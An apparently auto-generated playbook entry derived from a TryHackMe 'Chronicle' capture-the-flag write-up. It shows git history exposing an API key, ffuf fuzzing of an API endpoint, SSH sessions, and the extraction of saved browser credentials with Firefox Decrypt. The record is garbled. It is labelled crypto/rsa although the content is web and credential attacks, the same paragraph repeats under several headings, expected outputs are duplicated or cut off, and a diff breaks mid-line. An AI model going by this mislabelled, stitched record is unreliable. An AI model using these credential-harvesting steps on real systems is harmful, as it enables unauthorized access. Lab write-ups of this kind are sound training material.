# User Flag

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EFA3C6DC776B0B4C`
> Repository: psechoPATH/Tryhackme-Writeup
> Original path: Chronicle.md
> Source: https://github.com/psechoPATH/Tryhackme-Writeup/blob/22b348e8c79bd1af6a9746f353f40c2ad3908469/Chronicle.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

TryHackMe Chronicle link: https://tryhackme.com/room/chronicle

## Concept

TryHackMe Chronicle link: https://tryhackme.com/room/chronicle

## Objective

Reproduce the documented solution for User Flag and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Git enumeration
- Git enumeration (command 2)
- Git enumeration (command 3)
- Port 22 SSH

## Tools

nmap, ffuf, dirb, wget, python, pwntools, file, git

## Phases

### enumeration: Git enumeration

Running Forgot password works. we will do a simple reqeust with NULL key, and random username with POST parametre, its show invalid API key Now let's try our Key found in this command so let's try FUZZing the right user So we found the right user; let's do request whith what we have and Voila !!! we have username and password !!

```bash
git log -p
```

**Expected:** root@ubuntu:~/THM/Chronicle# ffuf -w /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt -X POST -d '{"key":"7454c2[hidden]]c0dbc7ef"}' -u http://{target_ip}:8081/api/FUZZ -fw 2

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v1.3.1 Kali Exclusive <3
________________________________________________

 :: Method           : POST
 :: URL              : http://{target_ip}:8081/api/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt
 :: Data             : {"key":"7454c[Hidden]]0dbc7ef"}
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,204,301,302,307,401,403,405
 :: Filter

### enumeration: Git enumeration (command 2)

Running Forgot password works. we will do a simple reqeust with NULL key, and random username with POST parametre, its show invalid API key Now let's try our Key found in this command so let's try FUZZing the right user So we found the right user; let's do request whith what we have and Voila !!! we have username and password !!

Documented artifact:
Author: root 
Date:   Fri Mar 26 22:34:33 2021 +0000

    Finishing Things

diff --git a/app.py b/app.py
index 8c729fd..cbf47f5 100644
--- a/app.py
+++ b/app.py
@@ -22,11 +22,11 @@ def info(uname):
     print("OK")
     data=request.get_json(force=True)
     print(data)
-    if(data['key']=='abcd'):
+    if(data['key']=='7454[HIDDEN]0dbc7ef'):
         if(uname=="admin"):
-            return '{"username":"admin","password":"password"}'
+            return '{"username":"admin","password":"password"}'     #Default Change them as required
         elif(uname=="someone"):
-            return '{"username":"someone","password":"someword"}'
+            return '{"username":"someone","password":"someword"}'   #Some other user
         else:
             return 'Invalid Username'
     else:
diff --git a/static/css/boot.css b/static/css/boot.css
new file mode 100644
index 0000000..86c5733
--- /dev/null
+++ b/static/css/boot.css
@@ -0,0 +1,803 @@
+/*Google Fonts*/
+@import url('https://fonts.googleapis.com/css?family=Montserrat:500,600,700');
+@import url('https://fonts.googleapis.com/css?family=Source+Sans+Pro:400,600,700');
+@import url("

**Expected:** root@ubuntu:~/THM/Chronicle# ffuf -w /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt -X POST -d '{"key":"7454c2[hidden]]c0dbc7ef"}' -u http://{target_ip}:8081/api/FUZZ -fw 2

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v1.3.1 Kali Exclusive <3
________________________________________________

 :: Method           : POST
 :: URL              : http://{target_ip}:8081/api/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt
 :: Data             : {"key":"7454c[Hidden]]0dbc7ef"}
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,204,301,302,307,401,403,405
 :: Filter

### enumeration: Git enumeration (command 3)

Running Forgot password works. we will do a simple reqeust with NULL key, and random username with POST parametre, its show invalid API key Now let's try our Key found in this command so let's try FUZZing the right user So we found the right user; let's do request whith what we have and Voila !!! we have username and password !!

```bash
git log -p
```

**Expected:** root@ubuntu:~/THM/Chronicle# ffuf -w /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt -X POST -d '{"key":"7454c2[hidden]]c0dbc7ef"}' -u http://{target_ip}:8081/api/FUZZ -fw 2

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v1.3.1 Kali Exclusive <3
________________________________________________

 :: Method           : POST
 :: URL              : http://{target_ip}:8081/api/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt
 :: Data             : {"key":"7454c[Hidden]]0dbc7ef"}
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,204,301,302,307,401,403,405
 :: Filter

### analysis: Port 22 SSH

let's try ssh with our creds. Got our first Flag. Looking fot intersting things let's try to move into this user we will use the Firefox Decrypt it's showing 2 profiles the second reqeust a password let's try various common password, the correct is "password1" we got new creds for carlJ user Website: https://incognito.com Username: 'dev' Password: <REDACTED_SECRET>' let's try ssh with the new creds

Documented artifact:
root@ubuntu:~/THM/Chronicle# ssh tommy@{target_ip}
The authenticity of host '{target_ip} ({target_ip})' can't be established.
ECDSA key fingerprint is SHA256:t0/3cHdK4vYAwCE2QefO+zIgTg0DipgMcPQLhnjgwhA.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '{target_ip}' (ECDSA) to the list of known hosts.
tommy@{target_ip}'s password: 
<REDACTED_SECRET> to Ubuntu 18.04.5 LTS (GNU/Linux 4.15.0-142-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Sun Aug  8 22:08:37 UTC 2021

  System load:  0.0               Processes:           98
  Usage of /:   60.5% of 8.79GB   Users logged in:     0
  Memory usage: 42%               IP address for eth0: {target_ip}
  Swap usage:   0%

73 packages can be updated.
1 update is a security update.

*** System restart required ***
Last login: Fri Apr 16 14:05:02 2021 from {target_ip}
tommy@incognito:~$ ls -lsa
total 44
4 drwxr-xr-x 7 tommy tommyV 4

**Expected:** showing 2 profiles the second reqeust a password let's try various common password, the correct is "password1" we got new creds for carlJ user Website: https://incognito.

### analysis: Port 22 SSH (command 2)

let's try ssh with our creds. Got our first Flag. Looking fot intersting things let's try to move into this user we will use the Firefox Decrypt it's showing 2 profiles the second reqeust a password let's try various common password, the correct is "password1" we got new creds for carlJ user Website: https://incognito.com Username: 'dev' Password: <REDACTED_SECRET>' let's try ssh with the new creds

Documented artifact:
tommy@incognito:~$ cd /home
tommy@incognito:/home$ ls -lsa
total 16
4 drwxr-xr-x  4 root  root   4096 Apr  3 20:27 .
4 drwxr-xr-x 26 root  root   4096 Jun 11 06:18 ..
4 drwxr-xr-x  8 carlJ carlJ  4096 Jun 11 06:22 carlJ
4 drwxr-xr-x  7 tommy tommyV 4096 Jun 11 06:22 tommyV
tommy@incognito:/home$

**Expected:** showing 2 profiles the second reqeust a password let's try various common password, the correct is "password1" we got new creds for carlJ user Website: https://incognito.

### analysis: Port 22 SSH (command 3)

let's try ssh with our creds. Got our first Flag. Looking fot intersting things let's try to move into this user we will use the Firefox Decrypt it's showing 2 profiles the second reqeust a password let's try various common password, the correct is "password1" we got new creds for carlJ user Website: https://incognito.com Username: 'dev' Password: <REDACTED_SECRET>' let's try ssh with the new creds

Documented artifact:
tommy@incognito:/home$ cd carlJ/
tommy@incognito:/home/carlJ$ ls -lsa
total 44
4 drwxr-xr-x 8 carlJ carlJ 4096 Jun 11 06:22 .
4 drwxr-xr-x 4 root  root  4096 Apr  3 20:27 ..
0 lrwxrwxrwx 1 root  root     9 Apr  3 13:44 .bash_history -> /dev/null
4 -rw-r--r-- 1 carlJ carlJ  220 Apr  4  2018 .bash_logout
4 -rw-r--r-- 1 carlJ carlJ 3772 Mar 26 23:32 .bashrc
4 drwx------ 4 carlJ carlJ 4096 Apr  3 20:24 .cache
4 drwxr-x--- 3 carlJ carlJ 4096 Apr  3 21:44 .config
4 drwx------ 3 carlJ carlJ 4096 Apr  3 21:44 .gnupg
4 drwxrwxr-x 3 carlJ carlJ 4096 Apr 16 14:08 .local
4 drwx------ 2 carlJ carlJ 4096 Apr 16 16:02 mailing
4 drwxr-xr-x 5 carlJ carlJ 4096 Mar 28 17:29 .mozilla
4 -rw-r--r-- 1 carlJ carlJ  808 Mar 26 23:32 .profile
tommy@incognito:/home/carlJ$

**Expected:** showing 2 profiles the second reqeust a password let's try various common password, the correct is "password1" we got new creds for carlJ user Website: https://incognito.

## Source

- Repository: `psechoPATH/Tryhackme-Writeup`
- Path: `Chronicle.md`
- Commit: `22b348e8c79bd1af6a9746f353f40c2ad3908469`
- URL: https://github.com/psechoPATH/Tryhackme-Writeup/blob/22b348e8c79bd1af6a9746f353f40c2ad3908469/Chronicle.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
